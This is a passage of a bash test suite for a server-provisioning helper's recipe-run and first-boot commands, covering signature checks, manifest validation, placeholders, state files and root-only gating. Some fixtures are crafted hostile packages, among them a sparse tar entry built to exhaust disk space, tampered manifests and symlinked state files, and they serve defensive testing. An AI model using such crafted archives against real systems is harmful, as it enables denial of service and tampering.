    pax_record "GNU.sparse.realsize=$2"
  } > "$pax"
  # The map: one part, of no bytes, at the end; the rest is a hole.
  printf '1\n%s\n0\n' "$2" > "$map"
  : > "$pkg"
  tar_block "$pkg" PaxHeaders/fingerprint.sh "$(wc -c < "$pax")" x
  tar_data "$pkg" "$pax"
  tar_block "$pkg" GNUSparseFile.0/fingerprint.sh 512 0
  tar_data "$pkg" "$map"
  # Then the other files: gzip reads two streams one after the other as one.
  gzip -c "$pkg" > "$pkg.gz"
  RELEASE_FILES=${RELEASE_FILES/stack\/fingerprint.sh/} rpack "$WORK/rsrc-$1" "$pkg.rest.gz"
  cat "$pkg.rest.gz" >> "$pkg.gz"
  rm "$pkg" "$pkg.rest.gz"
}
sparse_release sparsebig 16777216
sparse_release sparsefull 1048576
# Read out in full before the cap, the file fails on the file size limit (a stand-in for a full disk)
# with GNU tar; bsdtar left the hole out of the file, so its SHA-256 was wrong.
FSIZE=$(ulimit -S -f)
ulimit -S -f 4096
RDL="$WORK/rel-sparsebig" recipe refuse "a sparse file over 1 MB" "a file too large in the package: stack/fingerprint.sh" recipe-run 0.4.0 hetzner
nothing_ran "a sparse file over 1 MB"
RDL="$WORK/rel-sparsefull" recipe ok "a sparse file of 1 MB" "result ok" recipe-run 0.4.0 hetzner
ulimit -S -f "$FSIZE"
# A path under a file the manifest lists: it can't be read out.
remanifest underfile awk -v sha="$SHA_A" '{ print } / stack\/start.sh$/ { print "file " sha " stack/start.sh/x" }'
RDL="$WORK/rel-underfile" recipe refuse "a path under a file" "cannot read stack/start.sh/x from the package" recipe-run 0.4.0 hetzner
# A path that is a folder of a file read before it.
remanifest folderfile awk -v sha="$SHA_A" '{ print } / stack\/start.sh$/ { print "file " sha " stack" }'
RDL="$WORK/rel-folderfile" recipe refuse "a path that is a folder" "cannot read stack from the package" recipe-run 0.4.0 hetzner
absent "a path that is a folder: no size error" "integer expression"
RDL="$WORK/rel-extra" recipe ok "a file the manifest doesn't list is never read" "result ok" recipe-run 0.4.0 hetzner
absent "the extra file never runs" "echo extra"
# Placeholders: only the values, and only in the files a run uses.
# place_release <name> <path> <text>: the good source (or $WORK/rsrc-$FROM) with one file changed, as a
# release of its own.
place_release() {
  mkdir -p "$WORK/rsrc-$1"
  cp -R "$WORK/rsrc${FROM:+-$FROM}/." "$WORK/rsrc-$1"
  RSRC="$WORK/rsrc-$1" rfile "$2" "$3"
  RSRC="$WORK/rsrc-$1" release "$1"
}
place_release place stack/09-logs.sh 'echo {ranges}\n'
place_release placecheck stack/07-updates.check.sh 'test {npm}\n'
RDL="$WORK/rel-place" recipe refuse "a placeholder in a step it can't fill in" "a placeholder recipe-run can't fill in: {ranges} in stack/09-logs.sh" recipe-run 0.4.0 hetzner
nothing_ran "a placeholder in a step it can't fill in"
RDL="$WORK/rel-placecheck" recipe refuse "a placeholder in a check it can't fill in" "a placeholder recipe-run can't fill in: {npm} in stack/07-updates.check.sh" recipe-run 0.4.0 hetzner
place_release adjacent stack/09-logs.sh 'echo {user}{ranges}\n'
# shellcheck disable=SC2016 # bash's own braces
place_release inbash stack/09-logs.sh 'for user in a; do echo "${user}"; done\n'
# shellcheck disable=SC2016 # bash's own braces
place_release inword stack/07-updates.check.sh 'echo x{port}\n'
place_release adjacentok stack/09-logs.sh 'echo {user}{port}\n'
RDL="$WORK/rel-adjacent" recipe refuse "a placeholder right after a value" "a placeholder recipe-run can't fill in: {ranges} in stack/09-logs.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-inbash" recipe refuse "a value in bash's braces" "a value in bash's own braces, which recipe-run can't fill in safely: stack/09-logs.sh" recipe-run 0.4.0 hetzner
nothing_ran "a value in bash's braces"
RDL="$WORK/rel-inword" recipe refuse "a value right after a word" "a value in bash's own braces, which recipe-run can't fill in safely: stack/07-updates.check.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-adjacentok" recipe ok "two values side by side" "echo eeploi22" recipe-run 0.4.0 hetzner
awk 'NR <= 4 { print; next } NR == 5 { for (i = 0; i < 201; i++) printf "file %064d stack/f%d.sh\n", 0, i }' \
  "$WORK/rel-good/$M" > "$WORK/manifest-many"
mkdir -p "$WORK/rel-many"
cp "$WORK/manifest-many" "$WORK/rel-many/$M"
rsign "$WORK/rel-many/$M"
RDL="$WORK/rel-many" recipe refuse "more than 200 files" "more than 200 files in the manifest" recipe-run 0.4.0 hetzner

echo "== recipe-run: the run"
# What eeploi.com reads: stdout alone. A dry run's own lines are on stdout too, the steps' on stderr.
B='  '
ERR_TO=/dev/null recipe ok "a first run runs every always step" "recipe-run 0.4.0 hetzner ubuntu-26.04
step ran stack/00-apt-retries.sh
step ran stack/07-updates.sh
step ran stack/09-logs.sh
check ok" recipe-run 0.4.0 hetzner
ERR_TO=/dev/null recipe ok "then every check, in order" "check ok first-boot/00-lock-root.check.sh
check ok stack/00-apt-retries.check.sh
check ok stack/07-updates.check.sh
check ok stack/09-logs.check.sh" recipe-run 0.4.0 hetzner
# The dry run prints the state it would write, then the kept set, before the last line.
ERR_TO=/dev/null recipe ok "the last line" "write: $WORK/recipes-none/kept/list (644)
result ok" recipe-run 0.4.0 hetzner
recipe lacks "never a first-boot step" "run: first-boot/00-lock-root.sh"$'\n' recipe-run 0.4.0 hetzner
recipe lacks "never a window step" "ubuntu-26.04/01-packages.sh" recipe-run 0.4.0 hetzner
recipe lacks "never first-boot's start" "report_url" recipe-run 0.4.0 hetzner
recipe lacks "never the fingerprint" "run: stack/fingerprint.sh" recipe-run 0.4.0 hetzner
recipe ok "a step after start.sh and the values" "run: stack/09-logs.sh
  #!/usr/bin/env bash
  # eeploi provisioning for recipe-run. Run once as root on a fresh Ubuntu 26.04.
  set -euo pipefail
$B
  DEPLOY_USER=eeploi
  SSH_PORT=22
  PHP=8.4
  . /etc/os-release; [ \"${D}VERSION_ID\" = \"26.04\" ]
$B
  set -euo pipefail
  echo logs ${D}DEPLOY_USER" recipe-run 0.4.0 hetzner
# start.sh without set -e: the step still runs under it.
place_release nosete stack/start.sh '#!/usr/bin/env bash\n# eeploi provisioning for {name}.\n'
RDL="$WORK/rel-nosete" recipe ok "a step under set -e, whatever start.sh sets" "  PHP=8.4
  . /etc/os-release; [ \"${D}VERSION_ID\" = \"26.04\" ]
$B
  set -euo pipefail
  echo apt-retries" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-port" recipe ok "the values from recipes.conf" "SSH_PORT=10000
  PHP=8.3" recipe-run 0.4.0 hetzner
recipe ok "bash's own braces stay" "echo \"${D}{distro_id}\" \"${D}nrconf{restart}\"" recipe-run 0.4.0 hetzner
recipe ok "a check after the values, under set -e" "run: stack/07-updates.check.sh
  #!/usr/bin/env bash
  DEPLOY_USER=eeploi
  SSH_PORT=22
  PHP=8.4
  . /etc/os-release; [ \"${D}VERSION_ID\" = \"26.04\" ]
$B
  set -euo pipefail
  trap 'echo \"  ${D}BASH_COMMAND\" >&2' ERR
  echo check-updates ${D}PHP" recipe-run 0.4.0 hetzner
recipe ok "an audit line per step" "log: eeploi-helper: eeploi: recipe-run 0.4.0: step ran stack/07-updates.sh" recipe-run 0.4.0 hetzner
recipe ok "an audit line per run" "log: eeploi-helper: eeploi: recipe-run 0.4.0: result ok" recipe-run 0.4.0 hetzner
SHA_APT=$(rsha "$WORK/rsrc/stack/00-apt-retries.sh")
SHA_UPD=$(rsha "$WORK/rsrc/stack/07-updates.sh")
SHA_LOGS=$(rsha "$WORK/rsrc/stack/09-logs.sh")
recipe ok "the state after a good run" "  release 0.4.0
  step $SHA_APT stack/00-apt-retries.sh
  step $SHA_UPD stack/07-updates.sh
  step $SHA_LOGS stack/09-logs.sh
write: $WORK/recipes-none/state (644)" recipe-run 0.4.0 hetzner
state_dir same "release 0.4.0\nstep $SHA_APT stack/00-apt-retries.sh\nstep $SHA_UPD stack/07-updates.sh\nstep $SHA_LOGS stack/09-logs.sh\n"
state_dir changed "release 0.3.0\nstep $SHA_APT stack/00-apt-retries.sh\nstep $SHA_A stack/07-updates.sh\nstep $SHA_LOGS stack/09-logs.sh\n"
RSTATE="$WORK/recipes-same" ERR_TO=/dev/null recipe ok "unchanged steps don't run again" "step same stack/00-apt-retries.sh
step same stack/07-updates.sh
step same stack/09-logs.sh" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-same" recipe lacks "unchanged: no step runs" "run: stack/07-updates.sh"$'\n' recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-changed" ERR_TO=/dev/null recipe ok "only the changed step runs" "step same stack/00-apt-retries.sh
step ran stack/07-updates.sh
step same stack/09-logs.sh" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-changed" recipe ok "the changed step's new hash in the state" "  step $SHA_UPD stack/07-updates.sh" recipe-run 0.4.0 hetzner
printf 'fail stack/09-logs.check.sh\n' > "$WORK/results-drift"
RSTATE="$WORK/recipes-same" RRES="$WORK/results-drift" ERR_TO=/dev/null recipe fails "an unchanged step whose check fails runs again" "step same stack/07-updates.sh
step ran stack/09-logs.sh" recipe-run 0.4.0 hetzner
printf 'fail stack/07-updates.sh\n' > "$WORK/results-step"
RRES="$WORK/results-step" ERR_TO=/dev/null recipe fails "a failed step stops the steps after it" "step ran stack/00-apt-retries.sh
step failed stack/07-updates.sh
step skipped stack/09-logs.sh" recipe-run 0.4.0 hetzner
RRES="$WORK/results-step" ERR_TO=/dev/null recipe fails "after a failed step, the checks still run" "check ok stack/09-logs.check.sh
result failed" recipe-run 0.4.0 hetzner
RRES="$WORK/results-step" recipe fails "a failed step never runs the next one" "result failed" recipe-run 0.4.0 hetzner
absent "the step after a failed one does not run" "run: stack/09-logs.sh"$'\n'
RRES="$WORK/results-step" recipe fails "a skipped step in the system log" "log: eeploi-helper: eeploi: recipe-run 0.4.0: step skipped stack/09-logs.sh" recipe-run 0.4.0 hetzner
absent "no state after a failed step" "write: "
printf 'fail stack/07-updates.check.sh\n' > "$WORK/results-check"
RRES="$WORK/results-check" ERR_TO=/dev/null recipe fails "a failed check" "check ok stack/00-apt-retries.check.sh
check failed stack/07-updates.check.sh
check ok stack/09-logs.check.sh" recipe-run 0.4.0 hetzner
RRES="$WORK/results-check" ERR_TO=/dev/null recipe fails "a failed check fails the run" "result failed" recipe-run 0.4.0 hetzner
RRES="$WORK/results-check" recipe fails "a failed check keeps the steps' state" "write: $WORK/recipes-none/state (644)" recipe-run 0.4.0 hetzner

echo "== recipe-run: the times in the state"
NOW_AT=2026-11-22T10:00:00Z recipe ok "a first good run writes first and ran" "  first 2026-11-22T10:00:00Z
  ran 2026-11-22T10:00:00Z
  release 0.4.0" recipe-run 0.4.0 hetzner
state_dir dated "first 2026-11-01T08:00:00Z\nran 2026-11-10T09:00:00Z\nrelease 0.4.0\nstep $SHA_APT stack/00-apt-retries.sh\n"
RSTATE="$WORK/recipes-dated" NOW_AT=2026-11-22T10:00:00Z recipe ok "the first run's time is kept, ran is now" "  first 2026-11-01T08:00:00Z
  ran 2026-11-22T10:00:00Z
  release 0.4.0" recipe-run 0.4.0 hetzner
# A state from 1.1.0 has no times: the next run writes ran, never a first it can't know.
RSTATE="$WORK/recipes-same" NOW_AT=2026-11-22T10:00:00Z recipe ok "a 1.1.0 state gets ran" "  ran 2026-11-22T10:00:00Z" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-same" NOW_AT=2026-11-22T10:00:00Z recipe lacks "a 1.1.0 state never gets a first" "  first " recipe-run 0.4.0 hetzner
state_dir firsttwice "first 2026-11-01T08:00:00Z\nfirst 2026-11-02T08:00:00Z\nrelease 0.4.0\n"
state_dir rantwice "ran 2026-11-01T08:00:00Z\nran 2026-11-02T08:00:00Z\nrelease 0.4.0\n"
state_dir baddate "first 2026-11-01 08:00\nrelease 0.4.0\n"
state_dir localdate "ran 2026-11-01T08:00:00+01:00\nrelease 0.4.0\n"
RSTATE="$WORK/recipes-firsttwice" recipe refuse "state: first twice" "first is set twice" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-rantwice" recipe refuse "state: ran twice" "ran is set twice" recipe-run 0.4.0 hetzner
for bad in baddate localdate; do
  RSTATE="$WORK/recipes-$bad" recipe refuse "state: a time that isn't UTC to the second ($bad)" "invalid line in $WORK/recipes-$bad/state" recipe-run 0.4.0 hetzner
done

echo "== recipe-run: the kept checks and probes"
rfile stack/04-ssh.probe.sh 'echo port 22\n'
RELEASE_FILES="$RELEASE_FILES stack/04-ssh.probe.sh" release probe
RDL="$WORK/rel-probe" recipe ok "a good run keeps the values, the checks and the probes, in manifest order" "keep: $WORK/recipes-none/kept/stack/values.sh
keep: $WORK/recipes-none/kept/first-boot/00-lock-root.check.sh
keep: $WORK/recipes-none/kept/stack/00-apt-retries.check.sh
keep: $WORK/recipes-none/kept/stack/07-updates.check.sh
keep: $WORK/recipes-none/kept/stack/09-logs.check.sh
keep: $WORK/recipes-none/kept/stack/04-ssh.probe.sh
write: $WORK/recipes-none/kept/list (644)" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-probe" recipe lacks "never a step kept" "keep: $WORK/recipes-none/kept/stack/07-updates.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-probe" recipe lacks "never start.sh or the fingerprint kept" "kept/stack/start.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-probe" recipe ok "kept after the state" "write: $WORK/recipes-none/state (644)
keep: $WORK/recipes-none/kept/stack/values.sh" recipe-run 0.4.0 hetzner
RRES="$WORK/results-step" recipe fails "a failed step keeps nothing" "result failed" recipe-run 0.4.0 hetzner
absent "a failed step keeps nothing: no keep" "keep: "
RRES="$WORK/results-check" recipe fails "a failed check still keeps" "write: $WORK/recipes-none/kept/list (644)" recipe-run 0.4.0 hetzner
# kept_dir <name> <release>: a state folder with a kept set of that release, and no state.
kept_dir() {
  mkdir -p "$WORK/recipes-$1/kept/stack"
  chmod 755 "$WORK/recipes-$1" "$WORK/recipes-$1/kept" "$WORK/recipes-$1/kept/stack"
  printf 'DEPLOY_USER={user}\n' > "$WORK/recipes-$1/kept/stack/values.sh"
  printf 'release %s\ntarget %s\n%s stack/values.sh\n' "$2" "${3:-hetzner ubuntu-26.04}" "$(rsha "$WORK/recipes-$1/kept/stack/values.sh")" > "$WORK/recipes-$1/kept/list"
}
kept_dir keptsame 0.4.0
kept_dir keptold 0.3.0
kept_dir keptnew 0.5.0
kept_dir keptbroken 0.4.0
chmod 666 "$WORK/recipes-keptbroken/kept/stack/values.sh"
RSTATE="$WORK/recipes-keptsame" recipe ok "the same release again replaces the set" "write: $WORK/recipes-keptsame/kept/list (644)" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-keptnew" recipe lacks "an older release never replaces a newer set" "keep: " recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-keptold" recipe ok "a newer release replaces an older set" "write: $WORK/recipes-keptold/kept/list (644)" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-keptbroken" recipe ok "a set the report can't use is replaced" "write: $WORK/recipes-keptbroken/kept/list (644)" recipe-run 0.4.0 hetzner
kept_dir keptos 0.5.0 'hetzner ubuntu-24.04'
RSTATE="$WORK/recipes-keptos" recipe lacks "another OS doesn't let an older release replace a set" "keep: " recipe-run 0.4.0 hetzner
printf 'fail keep\n' > "$WORK/results-keep"
RRES="$WORK/results-keep" recipe ok "a set it can't keep: said" "the checks and probes were not kept for server-report: until a good run keeps them, the report runs none" recipe-run 0.4.0 hetzner
RRES="$WORK/results-keep" ERR_TO=/dev/null recipe ok "a set it can't keep doesn't stop the run" "write: $WORK/recipes-none/kept/list (644)
result ok" recipe-run 0.4.0 hetzner
RRES="$WORK/results-keep" ERR_TO=/dev/null recipe ok "a set it can't keep: the state was written before it" "write: $WORK/recipes-none/state (644)
keep: " recipe-run 0.4.0 hetzner
kept_dir keptos2 0.4.0 'hetzner ubuntu-24.04'
RSTATE="$WORK/recipes-keptos2" recipe ok "the same release replaces a set kept for another OS" "write: $WORK/recipes-keptos2/kept/list (644)" recipe-run 0.4.0 hetzner
check "server-report never keeps" test "$(grep -c 'recipes_keep "' "$HELPER")" -eq 1

echo "== first-boot: root itself, once"
# The release as the first boot needs it: the five values only, in every step and in first-boot's start.
mkdir -p "$WORK/rsrc-fb"
cp -R "$WORK/rsrc/." "$WORK/rsrc-fb"
fbfile() { RSRC="$WORK/rsrc-fb" rfile "$@"; }
fbfile first-boot/start.sh 'echo first-boot-start {user}\n'
fbfile first-boot/00-lock-root.sh 'echo lock-root\n'
fbfile ubuntu-26.04/01-packages.sh 'echo packages {php}\n'
RSRC="$WORK/rsrc-fb" release fb
# fb <ok|refuse|fails|lacks> <name> <expected> <args...>: as root itself (no SUDO_USER, user id 0), with
# the first-boot release.
fb() { local kind=$1; shift; AS=${AS-} RDL=${RDL:-$WORK/rel-fb} recipe "$kind" "$@"; }
FB_GATE="first-boot runs as root itself, never through sudo"
fb ok "root itself" "first-boot 0.4.0 hetzner ubuntu-26.04" first-boot 0.4.0 hetzner
fb ok "logged as root" "log: eeploi-helper: root: first-boot 0.4.0 hetzner" first-boot 0.4.0 hetzner
AS=eeploi fb refuse "through sudo, as the deploy user" "$FB_GATE" first-boot 0.4.0 hetzner
nothing_ran "through sudo, as the deploy user"
absent "through sudo: nothing is downloaded" "download: "
AS=root fb refuse "through sudo, as root" "$FB_GATE" first-boot 0.4.0 hetzner
AS=ploi fb refuse "through sudo, as another user" "$FB_GATE" first-boot 0.4.0 hetzner
RUID=1000 fb refuse "not root" "$FB_GATE" first-boot 0.4.0 hetzner
RUID='' fb refuse "the real user id, which is not root here" "$FB_GATE" first-boot 0.4.0 hetzner
if [ "$(id -u)" != 0 ]; then
  DRYRUN='' fb refuse "EEPLOI_HELPER_UID ignored without dry run" "$FB_GATE" first-boot 0.4.0 hetzner
else
  echo "note: the tests run as root here, skipped the user id override test"
fi
# Every other subcommand keeps the deploy user's one way in.
fb refuse "root itself: no other subcommand" "$GATE" version
fb refuse "root itself: no recipe-run" "$GATE" recipe-run 0.4.0 hetzner
fb refuse "root itself: no server-reboot" "$GATE" server-reboot
fb refuse "root itself: no subcommand" "$GATE"
fb refuse "no arguments" "usage: first-boot <version> <provider>" first-boot
fb refuse "extra argument" "usage: first-boot <version> <provider>" first-boot 0.4.0 hetzner x
fb refuse "an invalid version" "invalid version: 0.4" first-boot 0.4 hetzner
fb refuse "an invalid provider" "invalid provider: Hetzner" first-boot 0.4.0 Hetzner
RDL="$WORK/rel-do2" fb refuse "PROVIDER differs" "PROVIDER is hetzner in $WORK/etc-recipes-good/recipes.conf but do-2 was asked for, first-boot refused" first-boot 0.4.0 do-2
ETC_DIR="$WORK/etc-sites" fb refuse "no recipes.conf" "recipes.conf: this server was not built from a recipe that writes it, first-boot refused" first-boot 0.4.0 hetzner
BIN="$WORK/recipes-placeholder-helper" fb refuse "placeholder recipes key" "no recipes key in this build (RECIPES_PUBKEY is the placeholder), first-boot refused" first-boot 0.4.0 hetzner
RDL="$WORK/rel-otherkey" fb refuse "a bad signature" "signature check failed: $M, nothing ran" first-boot 0.4.0 hetzner
nothing_ran "first-boot: a bad signature"
FROM=fb package fbchanged 'printf "echo changed\n" >> ubuntu-26.04/01-packages.sh'
RDL="$WORK/rel-fbchanged" fb refuse "a changed file" "changed file: ubuntu-26.04/01-packages.sh" first-boot 0.4.0 hetzner
nothing_ran "first-boot: a changed file"
RDL="$WORK/rel-min-high" fb refuse "min-helper higher than this helper" "needs eeploi-helper $NEXT_MINOR or newer" first-boot 0.4.0 hetzner
# Once per server: after a good run here, never again; checked under the lock.
FB_DONE="a recipes state is already here"
RSTATE="$WORK/recipes-same" fb refuse "a state is there" "lock: $WORK/recipes-same/.lock
eeploi-helper: $FB_DONE ($WORK/recipes-same/state): first-boot refused" first-boot 0.4.0 hetzner
nothing_ran "a state is there"
absent "a state is there: nothing is downloaded" "download: "
RSTATE="$WORK/recipes-link" fb refuse "the state is a link" "$FB_DONE" first-boot 0.4.0 hetzner
RSTATE="$WORK/recipes-writable" fb refuse "a state it can't trust" "$FB_DONE" first-boot 0.4.0 hetzner
mkdir -p "$WORK/recipes-dangling"
chmod 755 "$WORK/recipes-dangling"
ln -s "$WORK/nowhere" "$WORK/recipes-dangling/state"
RSTATE="$WORK/recipes-dangling" fb refuse "the state is a link to nothing" "$FB_DONE" first-boot 0.4.0 hetzner
RSTATE="$WORK/recipes-keptsame" fb ok "a kept set without a state" "result ok" first-boot 0.4.0 hetzner
RRES="$WORK/results-locked" fb refuse "another run holds the lock" "another recipe-run is running" first-boot 0.4.0 hetzner
nothing_ran "first-boot: another run holds the lock"

echo "== first-boot: the release"
FROM=fb remanifest fbnostart sed '/ first-boot\/start.sh$/d'
FROM=fb remanifest fbstartstep sed 's#^file \([0-9a-f]*\) first-boot/start.sh$#step \1 always 0.1.0 0.1.0 - first-boot/start.sh#'
RDL="$WORK/rel-fbnostart" fb refuse "no first-boot/start.sh" "no first-boot/start.sh in the manifest" first-boot 0.4.0 hetzner
nothing_ran "no first-boot/start.sh"
RDL="$WORK/rel-fbstartstep" fb refuse "first-boot/start.sh as a step" "no first-boot/start.sh in the manifest" first-boot 0.4.0 hetzner
RDL="$WORK/rel-fbnostart" ERR_TO=/dev/null recipe ok "recipe-run needs no first-boot/start.sh" "result ok" recipe-run 0.4.0 hetzner
# Placeholders: the five values only, now also in first-boot and window steps and first-boot's start.
RDL="$WORK/rel-good" fb refuse "a placeholder in a first-boot step" "a placeholder first-boot can't fill in: {report_url} in first-boot/00-lock-root.sh" first-boot 0.4.0 hetzner
nothing_ran "a placeholder in a first-boot step"
FROM=fb place_release fbwindow ubuntu-26.04/01-packages.sh 'apt-get install {database}\n'
RDL="$WORK/rel-fbwindow" fb refuse "a placeholder in a window step" "a placeholder first-boot can't fill in: {database} in ubuntu-26.04/01-packages.sh" first-boot 0.4.0 hetzner
FROM=fb place_release fbstart first-boot/start.sh 'curl {report_url}\n'
RDL="$WORK/rel-fbstart" fb refuse "a placeholder in first-boot/start.sh" "a placeholder first-boot can't fill in: {report_url} in first-boot/start.sh" first-boot 0.4.0 hetzner
# shellcheck disable=SC2016 # bash's own braces
FROM=fb place_release fbbraces first-boot/00-lock-root.sh 'for user in a; do echo "${user}"; done\n'
RDL="$WORK/rel-fbbraces" fb refuse "a value in bash's braces in a first-boot step" "a value in bash's own braces, which first-boot can't fill in safely: first-boot/00-lock-root.sh" first-boot 0.4.0 hetzner
# recipe-run still never reads first-boot and window steps, or first-boot's start.
for name in fbwindow fbstart fbbraces; do
  RDL="$WORK/rel-$name" ERR_TO=/dev/null recipe ok "recipe-run doesn't check what it never runs ($name)" "result ok" recipe-run 0.4.0 hetzner
done
RDL="$WORK/rel-fb" recipe lacks "recipe-run never runs first-boot's start" "first-boot-start" recipe-run 0.4.0 hetzner

echo "== first-boot: the run"
ERR_TO=/dev/null fb ok "every step, whatever its marker, in manifest order, then every check" "first-boot 0.4.0 hetzner ubuntu-26.04
step ran first-boot/00-lock-root.sh
step ran stack/00-apt-retries.sh
step ran ubuntu-26.04/01-packages.sh
step ran stack/07-updates.sh
step ran stack/09-logs.sh
check ok first-boot/00-lock-root.check.sh
check ok stack/00-apt-retries.check.sh
check ok stack/07-updates.check.sh
check ok stack/09-logs.check.sh" first-boot 0.4.0 hetzner
fb ok "a step after start.sh, the values and first-boot's start" "run: ubuntu-26.04/01-packages.sh
  #!/usr/bin/env bash
  # eeploi provisioning for recipe-run. Run once as root on a fresh Ubuntu 26.04.
  set -euo pipefail
$B
  DEPLOY_USER=eeploi
  SSH_PORT=22
  PHP=8.4
  . /etc/os-release; [ \"${D}VERSION_ID\" = \"26.04\" ]
$B
  echo first-boot-start eeploi
$B
  set -euo pipefail
  echo packages 8.4" first-boot 0.4.0 hetzner
fb ok "an always step after first-boot's start too" "  echo first-boot-start eeploi
$B
  set -euo pipefail
  echo logs ${D}DEPLOY_USER" first-boot 0.4.0 hetzner
fb ok "a check as recipe-run runs it" "run: stack/07-updates.check.sh
  #!/usr/bin/env bash
  DEPLOY_USER=eeploi" first-boot 0.4.0 hetzner
fb lacks "first-boot's start never runs on its own" "run: first-boot/start.sh" first-boot 0.4.0 hetzner
fb lacks "never the fingerprint" "run: stack/fingerprint.sh" first-boot 0.4.0 hetzner
fb ok "an audit line per step" "log: eeploi-helper: root: first-boot 0.4.0: step ran ubuntu-26.04/01-packages.sh" first-boot 0.4.0 hetzner
fb ok "an audit line per run" "log: eeploi-helper: root: first-boot 0.4.0: result ok" first-boot 0.4.0 hetzner
SHA_LOCK=$(rsha "$WORK/rsrc-fb/first-boot/00-lock-root.sh")
SHA_PKG=$(rsha "$WORK/rsrc-fb/ubuntu-26.04/01-packages.sh")
NOW_AT=2026-12-06T10:00:00Z fb ok "the state has the always steps only" "  first 2026-12-06T10:00:00Z
  ran 2026-12-06T10:00:00Z
  release 0.4.0
  step $SHA_APT stack/00-apt-retries.sh
  step $SHA_UPD stack/07-updates.sh
  step $SHA_LOGS stack/09-logs.sh
write: $WORK/recipes-none/state (644)" first-boot 0.4.0 hetzner
absent "no first-boot step in the state" "step $SHA_LOCK"
absent "no window step in the state" "step $SHA_PKG"
fb ok "then the kept set" "keep: $WORK/recipes-none/kept/stack/values.sh
keep: $WORK/recipes-none/kept/first-boot/00-lock-root.check.sh
keep: $WORK/recipes-none/kept/stack/00-apt-retries.check.sh
keep: $WORK/recipes-none/kept/stack/07-updates.check.sh
keep: $WORK/recipes-none/kept/stack/09-logs.check.sh
write: $WORK/recipes-none/kept/list (644)
result ok" first-boot 0.4.0 hetzner
fb lacks "first-boot's start is not kept" "kept/first-boot/start.sh" first-boot 0.4.0 hetzner
# The state it writes is one recipe-run reads back: the same release finds every step the same.
state_dir fbdone "first 2026-12-06T10:00:00Z\nran 2026-12-06T10:00:00Z\nrelease 0.4.0\nstep $SHA_APT stack/00-apt-retries.sh\nstep $SHA_UPD stack/07-updates.sh\nstep $SHA_LOGS stack/09-logs.sh\n"
RSTATE="$WORK/recipes-fbdone" RDL="$WORK/rel-fb" ERR_TO=/dev/null recipe ok "then recipe-run finds every step the same" "step same stack/00-apt-retries.sh
step same stack/07-updates.sh
step same stack/09-logs.sh" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-fbdone" fb refuse "and first-boot never runs again" "$FB_DONE" first-boot 0.4.0 hetzner
printf 'fail ubuntu-26.04/01-packages.sh\n' > "$WORK/results-fbstep"
RRES="$WORK/results-fbstep" ERR_TO=/dev/null fb fails "a failed step skips the rest" "step ran stack/00-apt-retries.sh
step failed ubuntu-26.04/01-packages.sh
step skipped stack/07-updates.sh
step skipped stack/09-logs.sh
check ok first-boot/00-lock-root.check.sh" first-boot 0.4.0 hetzner
has "a failed step: result failed" "result failed"
RRES="$WORK/results-fbstep" fb fails "a failed step: the next one never runs" "step skipped stack/07-updates.sh" first-boot 0.4.0 hetzner
absent "a failed step: no step after it" "run: stack/07-updates.sh"$'\n'
absent "a failed step: no state" "write: "
absent "a failed step: nothing kept" "keep: "
has "a failed step: skipped, in the system log" "log: eeploi-helper: root: first-boot 0.4.0: step skipped stack/09-logs.sh"
RRES="$WORK/results-check" ERR_TO=/dev/null fb fails "a failed check" "check failed stack/07-updates.check.sh
check ok stack/09-logs.check.sh" first-boot 0.4.0 hetzner
RRES="$WORK/results-check" fb fails "a failed check keeps the state" "write: $WORK/recipes-none/state (644)" first-boot 0.4.0 hetzner
has "a failed check: result failed" "result failed"
fb lacks "never reads first-boot.conf" "first-boot.conf" first-boot 0.4.0 hetzner

echo "== first-boot: the output contract"
# The recipes' first-boot failure report reads these lines and exit codes. A change here breaks it:
# change it only together with the recipes.
# fb_lines: the result lines of the last call's stdout, in order; each must be one of the contract's.
fb_lines() {
  local line re='^(first-boot [0-9.]+ [a-z0-9-]+ [a-z0-9.-]+|step (ran|same|failed|skipped) [^ ]+|check (ok|failed) [^ ]+|result (ok|failed))$'
  LINES='' BAD=''
  while IFS= read -r line; do
    case "$line" in 'first-boot '*|'step '*|'check '*|'result '*) ;; *) continue ;; esac
    if [[ $line =~ $re ]]; then LINES="$LINES$line"$'\n'; else BAD="$BAD$line"$'\n'; fi
  done <<< "$OUT"
}
# contract <name> <exit> <lines> <args...>: first-boot exits with that code, and its stdout has exactly
# those result lines (none for a refusal), each in the contract's form.
contract() {
  local name=$1 code=$2 lines=$3
  shift 3
  ERR_TO=/dev/null fb call "$@"
  fb_lines
  if [ "$CODE" -eq "$code" ] && [ -z "$BAD" ] && [ "$LINES" = "${lines:+$lines$'\n'}" ]; then pass; else failure "contract: $name" "exit $CODE, expected $code and exactly:
$lines
got:
$LINES${BAD:+not in the contract:
$BAD}"; fi
}
contract "a good run: exit 0" 0 "first-boot 0.4.0 hetzner ubuntu-26.04
step ran first-boot/00-lock-root.sh
step ran stack/00-apt-retries.sh
step ran ubuntu-26.04/01-packages.sh
step ran stack/07-updates.sh
step ran stack/09-logs.sh
check ok first-boot/00-lock-root.check.sh
check ok stack/00-apt-retries.check.sh
check ok stack/07-updates.check.sh
check ok stack/09-logs.check.sh
result ok" first-boot 0.4.0 hetzner
RRES="$WORK/results-fbstep" contract "a failed step: the rest skipped, every check, exit 1" 1 "first-boot 0.4.0 hetzner ubuntu-26.04
step ran first-boot/00-lock-root.sh
step ran stack/00-apt-retries.sh
step failed ubuntu-26.04/01-packages.sh
step skipped stack/07-updates.sh
step skipped stack/09-logs.sh
check ok first-boot/00-lock-root.check.sh
check ok stack/00-apt-retries.check.sh
check ok stack/07-updates.check.sh
check ok stack/09-logs.check.sh
result failed" first-boot 0.4.0 hetzner
RRES="$WORK/results-check" contract "a failed check: exit 1" 1 "first-boot 0.4.0 hetzner ubuntu-26.04
step ran first-boot/00-lock-root.sh
